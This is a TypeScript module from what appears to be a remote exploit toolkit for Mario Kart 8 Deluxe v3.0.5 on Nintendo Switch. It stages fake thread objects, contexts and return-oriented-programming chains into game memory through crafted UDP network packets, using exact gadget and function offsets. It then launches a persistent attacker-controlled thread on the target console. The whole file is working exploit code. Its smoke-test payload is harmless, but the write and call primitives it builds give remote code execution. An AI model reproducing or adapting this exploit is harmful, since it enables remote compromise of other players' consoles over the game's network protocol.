/**
 * MK8DX v3.0.5 thread/ROP bridge prototype — milestone 2.
 *
 * Milestone 2 adds two capabilities on top of the one-shot worker thread:
 *   1. a safe two-argument native FS call primitive, and
 *   2. a persistent worker loop that repeatedly re-enters through the SDK
 *      context-restore gadget.
 *
 * Worker chain (all C-off against main_305_unpacked.nso / sdk_unpacked.nso):
 *   launcher main+0x573a90 -> CreateThread/StartThread(entry=main+0x573728,
 *     arg=obj) -> entry calls vtable[+0x10](obj) -> sdk+0x39cc5c restore-context
 *     with obj as context:
 *       1. callGadget(sdk+0x39a068) invokes nn::fs::GetEntryType(sdk+0x4ff30)
 *          with x0=fsOut and x1=fsPath ("/") — x1 is loaded by restore-context,
 *          x0 is set by the call gadget from x19.
 *       2. callGadget invokes nn::err::ShowApplicationError(appError) as the
 *          visible smoke-test proof that the FS call returned normally.
 *       3. callGadget invokes restore-context with loopContext; the loop
 *          context points SP/PC at loopRop and restores x1=fsPath,
 *          x19=fsOut, x20=GetEntryType.
 *       4. Persistent loop: GetEntryType(fsOut, "/") -> SleepThread(10 ms) ->
 *          restore-context(loopContext) -> repeat forever (paced, cooperative).
 *
 * Two context objects are used so the one-shot smoke path can transition into
 * a different persistent loop program without the host having to patch
 * anything after launch.
 *
 * Stack-direction rule: normal callees grow SP downward.  Both ROP chains
 * (smokeRop at the bottom of the staged data, loopRop immediately above it)
 * sit BELOW all staged object/context/APP_ERR/path/fsOut data, so callee
 * stack growth cannot overwrite anything still needed after a call.  The
 * zero run main+0x129a943..main+0x129d000 gives ~0x192d bytes of safe
 * downward stack below the smoke GetEntryType call SP (main+0x129c270).
 *
 * The worker thread's own CreateThread stack is allocated by the game
 * allocator via main+0x573a90 (S[0]=0, S[8]=0; Pia init clears the
 * 0x13406a8 flag that would skip the stack allocation).
 *
 * v3.0.5-only: main+0x573a90 main-code offsets shift on v3.0.4 by -0x18 and
 * are unverified there.  The caller passes a runtime profile so the Switch 2
 * BC sdk_base delta (currently +0xf3e0000 on fw 23.5.0; calibrate for 23.0.1)
 * is applied automatically to every SDK target.
 */

import { MAX_DISPLAY_TEXT_BYTES, SURVIVABLE_PACKET_GAP_MS } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import { buildApplicationErrorArg } from "../../core/error_arg.ts";
import { delay, type Logger } from "../../core/logger.ts";
import type { UdpSocket } from "../../core/udp.ts";
import type { ResolvedExploitOptions } from "../../options.ts";
import type { VersionProfile } from "../types.ts";
import { V305_PROFILE } from "../v305/profile.ts";
import {
  buildV304B1Packet,
  buildV304B1SurvivableCallPayload,
  buildV304B1SurvivableWritePayload,
  type V304B1BuildResult
} from "./rop.ts";

/** Main-relative offsets derived from main_305_unpacked.nso (C-off). */
export const V305_BRIDGE_MAIN_OFFSETS = {
  /** Object-only thread launcher wrapper (`TaskThread`-style start). */
  threadLauncher: 0x573a90,
  /** `str x20,[x19]; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  storeX20: 0x73c40,
  /** Scratch base; the bridge uses the verified zero run main+0x129b000..0x129d000. */
  scratch: 0x129b000
} as const;

/** SDK-relative offsets (SDK binary byte-identical on v3/v4; sdk_base is runtime-resolved). */
export const V305_BRIDGE_SDK_OFFSETS = {
  /** Restore context gadget: loads x2..x30, x0/x1, SP, PC from [x0]. */
  restoreContext: 0x39cc5c,
  /** `mov x0,x19; blr x20; mov w0,#1; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  callGadget: 0x39a068,
  /** `b .` fallback park loop. */
  parkLoop: 0x23794,
  /** nn::err::ShowApplicationError(ApplicationErrorArg const&). */
  showApplicationError: 0x11a770,
  /** nn::os::SleepThread(nn::TimeSpan) — pacing for the persistent loop. */
  sleepThread: 0x904f8,
  /** nn::fs::GetEntryType(DirectoryEntryType*, const char*). */
  getEntryType: 0x4ff30
} as const;

/**
 * Scratch layout relative to main+0x129b000.  The verified zero run is
 * main+0x129a943..main+0x129d000 (0x26bd bytes); the bridge stages data in
 * the upper part of main+0x129b000..main+0x129d000:
 *   [0x1270,0x12d0) one-shot smoke ROP chain (GetEntryType -> ShowApp -> restore loop)
 *   [0x12d0,0x1330) persistent loop ROP chain (GetEntryType -> Sleep -> restore loop)
 *   [0x1330,0x1b70) ApplicationErrorArg message/code stores (<=36-byte budget)
 *   [0x1b70,0x1d80) fake thread object / initial context (0x210 bytes)
 *   [0x1d80,0x1f90) persistent loop context (0x210 bytes)
 *   [0x1f90,0x1fa8) fake vtable (only +0x10 populated)
 *   [0x1fa8,0x1fb0) NUL-terminated thread name "mk8dxbr"
 *   [0x1fb0,0x1fc8) stack meta S (S[0]=ThreadType slot, S[8]=stack slot, S[0x10] byte)
 *   [0x1fc8,0x1fd0) NUL-terminated smoke-test FS path "/"
 *   [0x1fd0,0x1fd8) DirectoryEntryType output slot for GetEntryType
 */
export const V305_BRIDGE_LAYOUT = {
  smokeRop: 0x1270,
  loopRop: 0x12d0,
  appError: 0x1330,
  object: 0x1b70,
  loopContext: 0x1d80,
  vtable: 0x1f90,
  threadName: 0x1fa8,
  stackMeta: 0x1fb0,
  fsPath: 0x1fc8,
  fsOut: 0x1fd0,
  windowSize: 0x2000
} as const;

/** Byte offsets inside the initial context / fake thread object at layout.object. */
export const V305_BRIDGE_OBJECT_OFFSETS = {
  /** Fake vtable pointer, also new x0 after restore (unused by call gadget). */
  vtable: 0x00,
  /** Restore-context x1 = FS path pointer for GetEntryType (also unused by launcher). */
  x1: 0x08,
  /** Thread name pointer (also new x4 after restore). */
  threadName: 0x20,
  /** Stack meta S pointer (also new x6 after restore). */
  stackMeta: 0x30,
  /** Priority passed to CreateThread/SetThreadPriority (also new x8). */
  priority: 0x40,
  /** Stack size passed to CreateThread (also new x9). */
  stackSize: 0x48,
  /** Qword whose high 32 bits (+0x54) select the 6-arg CreateThread overload. */
  coreArg: 0x50,
  /** Context-restore x19 = GetEntryType DirectoryEntryType output pointer. */
  x19: 0x98,
  /** Context-restore x20 = GetEntryType function pointer. */
  x20: 0xa0,
  /** Context-restore SP. */
  sp: 0xf8,
  /** Context-restore PC. */
  pc: 0x100,
  /** Size of the context image read by the SDK restore gadget (through d31). */
  contextBytes: 0x210
} as const;

/** Byte offsets inside the persistent loop context at layout.loopContext. */
export const V305_BRIDGE_LOOP_CONTEXT_OFFSETS = {
  x1: 0x08,
  x19: 0x98,
  x20: 0xa0,
  sp: 0xf8,
  pc: 0x100
} as const;

/** Qword offsets inside the staged ROP chains. */
export const V305_BRIDGE_ROP_OFFSETS = {
  /** Frame consumed by callGadget after GetEntryType returns (smoke path). */
  smokeAfterFsX20: 0x00,
  smokeAfterFsX19: 0x08,
  smokeAfterFsX30: 0x18,
  /** Frame consumed by callGadget after ShowApplicationError returns. */
  smokeAfterShowX20: 0x20,
  smokeAfterShowX19: 0x28,
  smokeAfterShowX30: 0x38,
  /** Frame consumed by callGadget after loop GetEntryType returns. */
  loopAfterFsX20: 0x00,
  loopAfterFsX19: 0x08,
  loopAfterFsX30: 0x18,
  /** Frame consumed by callGadget after SleepThread returns. */
  loopAfterSleepX20: 0x20,
  loopAfterSleepX19: 0x28,
  loopAfterSleepX30: 0x38
} as const;

export const V305_BRIDGE_THREAD_NAME = "mk8dxbr";
export const V305_BRIDGE_THREAD_NAME_QWORD = Buffer.from(`${V305_BRIDGE_THREAD_NAME}\0`, "ascii").readBigUInt64LE(0);
export const V305_BRIDGE_FS_SMOKE_PATH = "/";
export const V305_BRIDGE_FS_SMOKE_PATH_QWORD = (() => {
  const bytes = Buffer.alloc(8);
  bytes.write(V305_BRIDGE_FS_SMOKE_PATH, 0, "ascii");
  return bytes.readBigUInt64LE(0);
})();
export const V305_BRIDGE_PRIORITY = 0x10;
export const V305_BRIDGE_THREAD_STACK_SIZE = 0x4000;
/** 10 ms pacing between persistent GetEntryType iterations (100 Hz). */
export const V305_BRIDGE_LOOP_SLEEP_NS = 10_000_000n;
/** High 32 bits of the qword at obj+0x50 are w6 at obj+0x54 = 0x80000000. */
export const V305_BRIDGE_CORE_QWORD = 0x8000000000000000n;

export interface V305BridgeWrite {
  label: string;
  /** Offset relative to main scratch base main+0x129b000 (layout offset). */
  layoutOffset: number;
  /** Main-relative address written by the V3-A clean-write packet. */
  mainRelativeOffset: bigint;
  /** Absolute address targeted by the V3-A clean-write packet. */
  address: bigint;
  value: bigint;
  buildResult: V304B1BuildResult;
  packet: Buffer;
}

export interface V305BridgePlan {
  profile: VersionProfile;
  mainBase: bigint;
  sdkBase: bigint;
  scratchRelative: bigint;
  scratchAbs: bigint;
  smokeRopAbs: bigint;
  loopRopAbs: bigint;
  appErrorAbs: bigint;
  objectAbs: bigint;
  loopContextAbs: bigint;
  vtableAbs: bigint;
  threadNameAbs: bigint;
  stackMetaAbs: bigint;
  fsPathAbs: bigint;
  fsOutAbs: bigint;
  threadStackSize: number;
  threadLauncherAbs: bigint;
  restoreContextAbs: bigint;
  callGadgetAbs: bigint;
  parkLoopAbs: bigint;
  showApplicationErrorAbs: bigint;
  sleepThreadAbs: bigint;
  getEntryTypeAbs: bigint;
  appErrorStores: Array<{ offset: number; value: bigint }>;
  writes: V305BridgeWrite[];
  stagingPackets: Buffer[];
  threadLaunchResult: V304B1BuildResult;
  threadLaunchPacket: Buffer;
  totalPackets: number;
}

/**
 * Build the complete pure v3.0.5 milestone-2 plan: V3-A qword staging packets
 * for ApplicationErrorArg + fake object/contexts/vtable + thread name + stack
 * meta + FS smoke path/output + smoke/loop ROP chains, followed by the V3-B
 * packet that calls main+0x573a90(objectAbs).
 */
export function buildV305BridgePlan(
  text: string,
  mainBase: bigint,
  profile: VersionProfile = V305_PROFILE
): V305BridgePlan {
  if (profile.chain !== "v304-b1-rop") {
    throw new Error(`v3.0.5 thread bridge requires a v3 B-1 profile, got ${profile.id} (${profile.chain})`);
  }
  if (profile.id !== "3.0.5") {
    throw new Error(
      `v3.0.5 thread bridge prototype only supports profile 3.0.5; profile ${profile.id} has unverified ` +
        "main+0x573a90/main+0x573728 thread-wrapper offsets"
    );
  }
  if (profile.offsets.scratch !== V305_BRIDGE_MAIN_OFFSETS.scratch) {
    throw new Error(
      `v3.0.5 thread bridge expects scratch main+0x${V305_BRIDGE_MAIN_OFFSETS.scratch.toString(16)}, ` +
        `got main+0x${profile.offsets.scratch.toString(16)}`
    );
  }
  checkU64(mainBase, "mainBase");
  if ((mainBase & 0xfffn) !== 0n) {
    throw new RangeError(
      `v3.0.5 thread bridge requires a page-aligned mainBase (worker stack derivation), got 0x${mainBase.toString(16)}`
    );
  }
  const appErrorBuild = buildApplicationErrorArg(text);
  if (appErrorBuild.textBytes.length > MAX_DISPLAY_TEXT_BYTES) {
    throw new RangeError(
      `v3.0.5 thread bridge supports at most ${MAX_DISPLAY_TEXT_BYTES} ASCII bytes, got ${appErrorBuild.textBytes.length}`
    );
  }
  for (const store of appErrorBuild.stores) {
    if (store.offset < 0 || V305_BRIDGE_LAYOUT.appError + store.offset + 8 > V305_BRIDGE_LAYOUT.object) {
      throw new RangeError(
        `ApplicationErrorArg store offset 0x${store.offset.toString(16)} would overlap the bridge object ` +
          `at layout+0x${V305_BRIDGE_LAYOUT.object.toString(16)}`
      );
    }
  }

  const scratchRelative = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch);
  const scratchAbs = checkU64(mainBase + scratchRelative, "v3.0.5 bridge scratch");
  const sdkBase = checkU64(mainBase + BigInt(profile.sdkBaseFromMain), "v3.0.5 bridge sdk base");
  const atLayout = (layoutOffset: number): bigint => {
    if (
      !Number.isInteger(layoutOffset) ||
      layoutOffset < 0 ||
      layoutOffset + 8 > V305_BRIDGE_LAYOUT.windowSize
    ) {
      throw new RangeError(`v3.0.5 thread bridge layout offset 0x${layoutOffset.toString(16)} out of scratch window`);
    }
    return scratchAbs + BigInt(layoutOffset);
  };

  const smokeRopAbs = atLayout(V305_BRIDGE_LAYOUT.smokeRop);
  const loopRopAbs = atLayout(V305_BRIDGE_LAYOUT.loopRop);
  const appErrorAbs = atLayout(V305_BRIDGE_LAYOUT.appError);
  const objectAbs = atLayout(V305_BRIDGE_LAYOUT.object);
  const loopContextAbs = atLayout(V305_BRIDGE_LAYOUT.loopContext);
  const vtableAbs = atLayout(V305_BRIDGE_LAYOUT.vtable);
  const threadNameAbs = atLayout(V305_BRIDGE_LAYOUT.threadName);
  const stackMetaAbs = atLayout(V305_BRIDGE_LAYOUT.stackMeta);
  const fsPathAbs = atLayout(V305_BRIDGE_LAYOUT.fsPath);
  const fsOutAbs = atLayout(V305_BRIDGE_LAYOUT.fsOut);

  const threadLauncherAbs = checkU64(
    mainBase + BigInt(V305_BRIDGE_MAIN_OFFSETS.threadLauncher),
    "v3.0.5 thread launcher"
  );
  const restoreContextAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.restoreContext),
    "v3.0.5 restore-context gadget"
  );
  const callGadgetAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.callGadget), "v3.0.5 call gadget");
  const parkLoopAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.parkLoop), "v3.0.5 park loop");
  const showApplicationErrorAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.showApplicationError),
    "v3.0.5 ShowApplicationError"
  );
  const sleepThreadAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.sleepThread),
    "v3.0.5 SleepThread"
  );
  const getEntryTypeAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.getEntryType),
    "v3.0.5 GetEntryType"
  );

  const writes: V305BridgeWrite[] = [];
  const pushWrite = (layoutOffset: number, value: bigint, label: string): void => {
    if ((layoutOffset & 7) !== 0) {
      throw new RangeError(`v3.0.5 thread bridge write offset 0x${layoutOffset.toString(16)} is not 8-byte aligned`);
    }
    const mainRelativeOffset = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch) + BigInt(layoutOffset);
    const address = atLayout(layoutOffset);
    const checkedValue = checkU64(value, `v3.0.5 bridge write ${label}`);
    const buildResult = buildV304B1SurvivableWritePayload(mainBase, checkedValue, mainRelativeOffset, { profile });
    writes.push({
      label,
      layoutOffset,
      mainRelativeOffset,
      address,
      value: checkedValue,
      buildResult,
      packet: buildV304B1Packet(buildResult.payload)
    });
  };

  const ropWrite = (
    chainBase: number,
    frameOffset: number,
    value: bigint,
    label: string
  ): void => pushWrite(chainBase + frameOffset, value, label);

  // 1) ApplicationErrorArg words for the worker-thread ShowApplicationError smoke test.
  for (const store of appErrorBuild.stores) {
    pushWrite(
      V305_BRIDGE_LAYOUT.appError + store.offset,
      store.value,
      `ApplicationErrorArg+0x${store.offset.toString(16)}`
    );
  }

  // 2) Fake vtable: [vtable+0x10] = SDK restore-context gadget.
  pushWrite(
    V305_BRIDGE_LAYOUT.vtable + 0x10,
    restoreContextAbs,
    "fake vtable[+0x10]=restore-context"
  );

  // 3) NUL-terminated thread name (8 bytes including NUL).
  pushWrite(V305_BRIDGE_LAYOUT.threadName, V305_BRIDGE_THREAD_NAME_QWORD, "thread name");

  // 4) Stack meta S: zero ThreadType and stack slots so main+0x573a90
  // allocates a fresh ThreadType and stack block from the game allocator.
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x00, 0n, "stackMeta[0]=ThreadType slot reset");
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x08, 0n, "stackMeta[8]=stack slot reset (allocator path)");

  // 5) Smoke-test FS path and DirectoryEntryType output slot.
  pushWrite(V305_BRIDGE_LAYOUT.fsPath, V305_BRIDGE_FS_SMOKE_PATH_QWORD, "fsPath='/'");
  pushWrite(V305_BRIDGE_LAYOUT.fsOut, 0n, "fsOut reset");

  // 6) One-shot smoke ROP chain at smokeRop:
  //    initial callGadget invokes GetEntryType(fsOut, "/") using restore x1=path;
  //    frame0 switches to ShowApplicationError(appError);
  //    frame1 restores loopContext to enter the persistent loop.
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterFsX20,
    showApplicationErrorAbs,
    "smoke ROP after FS x20=ShowApplicationError"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterFsX19,
    appErrorAbs,
    "smoke ROP after FS x19=ApplicationErrorArg"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterFsX30,
    callGadgetAbs,
    "smoke ROP after FS x30=call gadget"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterShowX20,
    restoreContextAbs,
    "smoke ROP after ShowApp x20=restore-context"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterShowX19,
    loopContextAbs,
    "smoke ROP after ShowApp x19=loopContext"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.smokeRop,
    V305_BRIDGE_ROP_OFFSETS.smokeAfterShowX30,
    callGadgetAbs,
    "smoke ROP after ShowApp x30=call gadget"
  );

  // 7) Persistent loop ROP chain at loopRop:
  //    GetEntryType(fsOut, "/") -> SleepThread(10 ms) -> restore loopContext.
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterFsX20,
    sleepThreadAbs,
    "loop ROP after FS x20=SleepThread"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterFsX19,
    V305_BRIDGE_LOOP_SLEEP_NS,
    "loop ROP after FS x19=10 ms"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterFsX30,
    callGadgetAbs,
    "loop ROP after FS x30=call gadget"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterSleepX20,
    restoreContextAbs,
    "loop ROP after Sleep x20=restore-context"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterSleepX19,
    loopContextAbs,
    "loop ROP after Sleep x19=loopContext"
  );
  ropWrite(
    V305_BRIDGE_LAYOUT.loopRop,
    V305_BRIDGE_ROP_OFFSETS.loopAfterSleepX30,
    callGadgetAbs,
    "loop ROP after Sleep x30=call gadget"
  );

  // 8) Initial fake thread object + context-restore state.
  const obj = V305_BRIDGE_OBJECT_OFFSETS;
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.vtable, vtableAbs, "object+0x00 vtable");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.x1, fsPathAbs, "object+0x08 restore x1=fsPath");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.threadName, threadNameAbs, "object+0x20 thread name ptr");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.stackMeta, stackMetaAbs, "object+0x30 stack meta ptr");
  pushWrite(
    V305_BRIDGE_LAYOUT.object + obj.priority,
    BigInt(V305_BRIDGE_PRIORITY),
    "object+0x40 priority"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.object + obj.stackSize,
    BigInt(V305_BRIDGE_THREAD_STACK_SIZE),
    "object+0x48 stack size"
  );
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.coreArg, V305_BRIDGE_CORE_QWORD, "object+0x54 w6=0x80000000");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.x19, fsOutAbs, "object+0x98 restore x19=fsOut");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.x20, getEntryTypeAbs, "object+0xa0 restore x20=GetEntryType");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.sp, smokeRopAbs, "object+0xf8 restore SP=smokeRop");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.pc, callGadgetAbs, "object+0x100 restore PC=call gadget");

  // 9) Persistent loop context state.
  const loopCtx = V305_BRIDGE_LOOP_CONTEXT_OFFSETS;
  pushWrite(
    V305_BRIDGE_LAYOUT.loopContext + loopCtx.x1,
    fsPathAbs,
    "loopContext+0x08 x1=fsPath"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.loopContext + loopCtx.x19,
    fsOutAbs,
    "loopContext+0x98 x19=fsOut"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.loopContext + loopCtx.x20,
    getEntryTypeAbs,
    "loopContext+0xa0 x20=GetEntryType"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.loopContext + loopCtx.sp,
    loopRopAbs,
    "loopContext+0xf8 SP=loopRop"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.loopContext + loopCtx.pc,
    callGadgetAbs,
    "loopContext+0x100 PC=call gadget"
  );

  const threadLaunchResult = buildV304B1SurvivableCallPayload(
    mainBase,
    V305_BRIDGE_MAIN_OFFSETS.threadLauncher,
    objectAbs,
    { profile }
  );
  const threadLaunchPacket = buildV304B1Packet(threadLaunchResult.payload);

  return {
    profile,
    mainBase,
    sdkBase,
    scratchRelative,
    scratchAbs,
    smokeRopAbs,
    loopRopAbs,
    appErrorAbs,
    objectAbs,
    loopContextAbs,
    vtableAbs,
    threadNameAbs,
    stackMetaAbs,
    fsPathAbs,
    fsOutAbs,
    threadStackSize: V305_BRIDGE_THREAD_STACK_SIZE,
    threadLauncherAbs,
    restoreContextAbs,
    callGadgetAbs,
    parkLoopAbs,
    showApplicationErrorAbs,
    sleepThreadAbs,
    getEntryTypeAbs,
    appErrorStores: appErrorBuild.stores.map((store) => ({ offset: store.offset, value: store.value })),
    writes,
    stagingPackets: writes.map((write) => write.packet),
    threadLaunchResult,
    threadLaunchPacket,
    totalPackets: writes.length + 1
  };
}

export interface V305BridgeSummary {
  packetsSent: number;
  stagingPackets: number;
  callPacketLength: number;
  lastPacketLength: number;
  innerLen: number;
  bodyLen: number;
  rawLen: number;
  scratch: bigint;
  scratchRelative: bigint;
  callTarget: bigint;
  callArg: bigint;
  stores: Array<{ offset: number; value: bigint }>;
  callResult: V304B1BuildResult;
  objectAbs?: bigint;
  loopContextAbs?: bigint;
  fsPathAbs?: bigint;
  fsOutAbs?: bigint;
  smokeRopAbs?: bigint;
  loopRopAbs?: bigint;
  getEntryTypeAbs?: bigint;
}

/**
 * Send the milestone-2 bridge staging V3-A packets (one qword per packet with
 * the clean-return 100 ms gap) and finally the V3-B thread-launch packet.
 */
export async function sendV305ThreadBridgePackets(
  options: ResolvedExploitOptions,
  profile: VersionProfile,
  socketB: UdpSocket,
  mainBase: bigint,
  logger: Logger,
  stageLabel = "[5/6]",
  delayFn: (ms: number) => Promise<void> = delay
): Promise<V305BridgeSummary> {
  const plan = buildV305BridgePlan(options.text, mainBase, profile);
  logger.info(
    `${stageLabel} v3.0.5 thread bridge milestone 2: staging ${plan.writes.length} V3-A clean-write qwords at scratch ` +
      `main+0x${plan.scratchRelative.toString(16)} (zero run main+0x129b000..+0x2000), then one V3-B call to ` +
      `thread launcher main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)} with x0=` +
      `0x${plan.objectAbs.toString(16)}...`
  );
  logger.debug(
    `${stageLabel} bridge addresses: smokeRop=0x${plan.smokeRopAbs.toString(16)} ` +
      `loopRop=0x${plan.loopRopAbs.toString(16)} appErr=0x${plan.appErrorAbs.toString(16)} ` +
      `obj=0x${plan.objectAbs.toString(16)} loopCtx=0x${plan.loopContextAbs.toString(16)} ` +
      `vtable=0x${plan.vtableAbs.toString(16)} name=0x${plan.threadNameAbs.toString(16)} ` +
      `stackMeta=0x${plan.stackMetaAbs.toString(16)} fsPath=0x${plan.fsPathAbs.toString(16)} ` +
      `fsOut=0x${plan.fsOutAbs.toString(16)} workerStackSize=0x${plan.threadStackSize.toString(16)} ` +
      `sdkBase=0x${plan.sdkBase.toString(16)}`
  );
  logger.debug(
    `${stageLabel} bridge worker chain: GetEntryType=0x${plan.getEntryTypeAbs.toString(16)}(` +
      `fsOut, ${JSON.stringify(V305_BRIDGE_FS_SMOKE_PATH)}); ShowApplicationError=` +
      `0x${plan.showApplicationErrorAbs.toString(16)}; restoreContext=0x${plan.restoreContextAbs.toString(16)}; ` +
      `callGadget=0x${plan.callGadgetAbs.toString(16)}; SleepThread=0x${plan.sleepThreadAbs.toString(16)} ` +
      `(pacing=${V305_BRIDGE_LOOP_SLEEP_NS.toString()} ns)`
  );

  for (let i = 0; i < plan.writes.length; i += 1) {
    const write = plan.writes[i];
    await socketB.send(write.packet, options.piaPort, options.targetHost);
    logger.debug(
      `${stageLabel} bridge V3-A ${i + 1}/${plan.writes.length}: ${write.label} = ` +
        `0x${write.value.toString(16)} -> 0x${write.address.toString(16)} ` +
        `(layout+0x${write.layoutOffset.toString(16)}, main+0x${write.mainRelativeOffset.toString(16)}), ` +
        `raw=0x${write.packet.length.toString(16)}`
    );
    await delayFn(SURVIVABLE_PACKET_GAP_MS);
  }

  await socketB.send(plan.threadLaunchPacket, options.piaPort, options.targetHost);
  logger.info(
    `${stageLabel} Sent V3-B thread-launch B-1 packet from ${socketB.boundAddress()} to ` +
      `${options.targetHost}:${options.piaPort} (raw=0x${plan.threadLaunchPacket.length.toString(16)}): ` +
      `main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)}(obj=0x${plan.objectAbs.toString(16)}). ` +
      `Success criterion: worker thread calls nn::fs::GetEntryType(&out, "/") once, then displays the Error applet ` +
      `with ${JSON.stringify(options.text)}; after dismissal it enters the persistent GetEntryType + ` +
      `${V305_BRIDGE_LOOP_SLEEP_NS.toString()} ns SleepThread loop (~100 Hz) while the game UI stays responsive. ` +
      "The worker loop runs until the game exits."
  );
  await delayFn(options.waitMs);

  return {
    packetsSent: plan.totalPackets,
    stagingPackets: plan.writes.length,
    callPacketLength: plan.threadLaunchPacket.length,
    lastPacketLength: plan.threadLaunchPacket.length,
    innerLen: plan.threadLaunchResult.innerLen,
    bodyLen: plan.threadLaunchResult.bodyLen,
    rawLen: plan.threadLaunchResult.rawLen,
    scratch: plan.scratchAbs,
    scratchRelative: plan.scratchRelative,
    callTarget: plan.threadLauncherAbs,
    callArg: plan.objectAbs,
    stores: plan.writes.map((write) => ({ offset: write.layoutOffset, value: write.value })),
    callResult: plan.threadLaunchResult,
    objectAbs: plan.objectAbs,
    loopContextAbs: plan.loopContextAbs,
    fsPathAbs: plan.fsPathAbs,
    fsOutAbs: plan.fsOutAbs,
    smokeRopAbs: plan.smokeRopAbs,
    loopRopAbs: plan.loopRopAbs,
    getEntryTypeAbs: plan.getEntryTypeAbs
  };
}
